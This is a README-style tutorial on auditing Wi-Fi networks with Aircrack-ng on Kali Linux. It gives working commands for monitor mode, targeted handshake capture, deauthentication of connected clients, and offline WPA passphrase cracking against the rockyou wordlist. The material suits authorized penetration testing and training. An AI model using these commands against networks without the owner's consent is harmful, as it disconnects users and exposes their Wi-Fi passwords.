# Wireless Security Auditing with Aircrack-ng

This repository contains a comprehensive, step-by-step technical guide for conducting wireless network security audits using the **Aircrack-ng** suite on Kali Linux. This documentation is intended strictly for educational purposes, network security research, and authorized penetration testing of networks you own or have explicit permission to test.

---

## 📋 Prerequisites & Requirements

* **Operating System:** Kali Linux (Native dual-boot or Live USB preferred. Standard Virtual Machines will not recognize internal PCIe Wi-Fi cards directly).
* **Hardware:** A wireless network interface card (NIC) that natively supports **Monitor Mode** and **Packet Injection**.
* **Privileges:** Root or `sudo` administrative access on your Linux terminal.

---

## 🛠️ Step 1: Environment Preparation & Installation

Before beginning, ensure your system's package database is fully updated and the Aircrack-ng suite is correctly installed to avoid any 404 repository errors.

```bash
# Update package lists to fetch the latest download links
sudo apt update

# Fix any missing dependencies or broken packages from previous attempts
sudo apt install --fix-missing

# Install the Aircrack-ng suite
sudo apt install aircrack-ng

```
## 📡 Step 2: Identify and Enable Monitor Mode
By default, network cards operate in "Managed Mode" (listening only to traffic explicitly addressed to your device). We must switch the card to "Monitor Mode" to capture all ambient wireless traffic.
 1. **Identify your wireless interface name:**
   ```bash
   sudo airmon-ng
   
   ```
   *Note the interface name under the **Interface** column (commonly wlan0 or wlo1).*
 2. **Enable Monitor Mode:**
   ```bash
   sudo airmon-ng start wlan0
   
   ```
   *(Replace wlan0 with your specific interface name).*
 3. **Verify the configuration:**
   Run iwconfig. Your interface name should now appear as **wlan0mon**, and the Mode field should explicitly state **Monitor**.
## 🔍 Step 3: Reconnaissance (Scanning the Airwaves)
Scan the surrounding environment to locate the target Access Point (AP).
```bash
sudo airodump-ng wlan0mon

```
A live table of nearby networks will populate. Identify your target network and document the following critical values:
 * **BSSID:** The MAC address of the target router (e.g., 00:11:22:33:44:55).
 * **CH:** The specific channel the router is broadcasting on (e.g., 6).
Once you have identified the target, press **Ctrl + C** to terminate the global network scan.
## 📸 Step 4: Targeted Packet Capture (The Catcher)
You must now lock your wireless card onto the target router's specific channel to capture the cryptographic **4-way handshake** when a client authenticates.
```bash
sudo airodump-ng -c [CHANNEL] --bssid [TARGET_BSSID] -w psk wlan0mon

```
*Example:*
```bash
sudo airodump-ng -c 6 --bssid 00:11:22:33:44:55 -w psk wlan0mon

```
> ⚠️ **CRITICAL:** Leave this terminal window open and running. This process acts as your network recorder and must stay active to catch the handshake payload.
> 
## ⚡ Step 5: Active Deauthentication Attack (The Catalyst)
Instead of waiting passively for a user to connect to the network, open a **second terminal window** to send forced deauthentication frames. This temporarily disconnects a legitimate client, forcing their device to automatically reconnect and broadcast the handshake.
```bash
sudo aireplay-ng -0 5 -a [TARGET_BSSID] wlan0mon

```
 * -0 5 specifies a deauthentication attack sending 5 bursts of packets.
 * -a designates the target Access Point's BSSID.
### Verification:
Look back at your **first terminal window** (running Step 4). In the top-right corner of the interface, you should see the confirmation text appear:
WPA handshake: 00:11:22:33:44:55.
Once this appears, press **Ctrl + C** in your capture window to stop recording data.
## 🔑 Step 6: Offline Passphrase Cracking
With the encrypted handshake saved to your local disk (saved automatically as psk-01.cap), you can now attempt to crack the pre-shared key (PSK) using a wordlist database.
Kali Linux includes a native wordlist database named rockyou.txt.
 1. **Extract the default wordlist (if using it for the first time):**
   ```bash
   sudo gzip -d /usr/share/wordlists/rockyou.txt.gz
   
   ```
 2. **Execute the cracking sequence:**
   ```bash
   aircrack-ng -w /usr/share/wordlists/rockyou.txt psk-01.cap
   
   ```
Aircrack-ng will mathematically compare the hashes. If the passphrase exists within your wordlist, the software will output **KEY FOUND!** along with the plaintext Wi-Fi password.
## 🧹 Step 7: Post-Audit Network Cleanup
After the audit is complete, restore your wireless adapter back to its default network state so you can connect to the internet normally.
```bash
# Stop monitor mode
sudo airmon-ng stop wlan0mon

# Restart the Linux network manager service to restore Wi-Fi connectivity
sudo systemctl restart NetworkManager

```
## ⚖️ Legal & Ethical Disclaimer
This documentation is provided exclusively for authorized security testing, educational review, and defensive hardening. Running network attacks against wireless infrastructure without explicit, written consent from the network owner is illegal in most jurisdictions and constitutes a violation of local computer crime laws.
```

```
